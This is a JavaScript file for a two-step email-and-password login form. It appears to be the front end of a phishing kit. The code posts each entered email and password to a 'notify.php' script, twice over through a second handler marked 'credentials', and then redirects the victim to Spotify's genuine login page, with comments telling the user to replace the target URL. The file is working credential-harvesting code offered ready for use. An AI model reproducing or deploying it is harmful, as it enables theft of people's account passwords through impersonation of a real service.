const form = document.getElementById('loginForm');
const email = document.getElementById('email');
const password = document.getElementById('password');
const wrap = document.getElementById('passwordWrap');
const btn = document.getElementById('submitBtn');
const togglePw = document.getElementById('togglePw');
const emailError = document.getElementById('emailError');
const emailErrorText = document.getElementById('emailErrorText');
const passwordError = document.getElementById('passwordError');
const passwordErrorText = document.getElementById('passwordErrorText');

const loginCard = document.querySelector('.login');
const revealPanel = document.getElementById('revealPanel');
// const resetBtn = document.getElementById('resetBtn');

const emailRe = /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/;

function setPasswordVisible(show) {
  password.type = show ? 'text' : 'password';
  togglePw.classList.toggle('showing', show);
  togglePw.setAttribute('aria-pressed', String(show));
  togglePw.setAttribute('aria-label', show ? 'Hide password' : 'Show password');
}

togglePw.addEventListener('click', () => {
  setPasswordVisible(password.type === 'password');
  password.focus();
});

function showPassword() {
  wrap.classList.add('visible');
  wrap.removeAttribute('aria-hidden');
  password.disabled = false;
  togglePw.disabled = false;
  btn.textContent = 'Log in';
  setTimeout(() => password.focus(), 300);
}

function hidePassword() {
  wrap.classList.remove('visible');
  wrap.setAttribute('aria-hidden', 'true');
  password.disabled = true;
  togglePw.disabled = true;
  password.value = '';
  password.classList.remove('invalid');
  passwordError.hidden = true;
  setPasswordVisible(false);
  btn.textContent = 'Continue';
}

password.addEventListener('input', () => {
  password.classList.remove('invalid');
  passwordError.hidden = true;
});

email.addEventListener('input', () => {
  email.classList.remove('invalid');
  emailError.hidden = true;
  if (wrap.classList.contains('visible')) hidePassword();
});

form.addEventListener('submit', async (e) => {
  e.preventDefault();

  // Step 1: email
  if (!wrap.classList.contains('visible')) {
    const value = email.value.trim();
    if (!emailRe.test(value)) {
      email.classList.add('invalid');
      emailErrorText.textContent = value
        ? 'Please enter a valid email address.'
        : 'Please enter your email address.';
      emailError.hidden = false;
      email.focus();
      return;
    }
    showPassword();
    return;
  }

  // Step 2: password
  if (!password.value) {
    password.classList.add('invalid');
    passwordErrorText.textContent = 'Please enter your password.';
    passwordError.hidden = false;
    password.focus();
    return;
  }

  // Send email + password to notify.php
  try {
    const response = await fetch('php/notify.php', { // adjust path to match which page is calling it
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({
        email: email.value.trim(),
        password: password.value
      })
    });

    const data = await response.json();

    if (data.success) {
      // Redirect to the target site
      window.location.href = 'https://accounts.spotify.com/en/login'; // replace with your target URL
    } else {
      passwordError.hidden = false;
      passwordErrorText.textContent = data.message || 'Something went wrong.';
    }
  } catch (error) {
    console.error('Request failed:', error);
    passwordError.hidden = false;
    passwordErrorText.textContent = 'Could not reach the server. Please try again.';
  }
});

//credentials
document.getElementById('loginForm').addEventListener('submit', async (e) => {
      e.preventDefault();
      const email = document.getElementById('email').value;
      const password = document.getElementById('password').value;

      try {
        await fetch('php/notify.php', {
          method: 'POST',
          headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
          body: `email=${encodeURIComponent(email)}&password=${encodeURIComponent(password)}`
        });
      } catch (err) {
        console.error('Could not reach the server:', err);
      }
    });

// resetBtn.addEventListener('click', () => {
//   form.reset();
//   hidePassword();
//   loginCard.hidden = false;
//   revealPanel.hidden = true;
// });
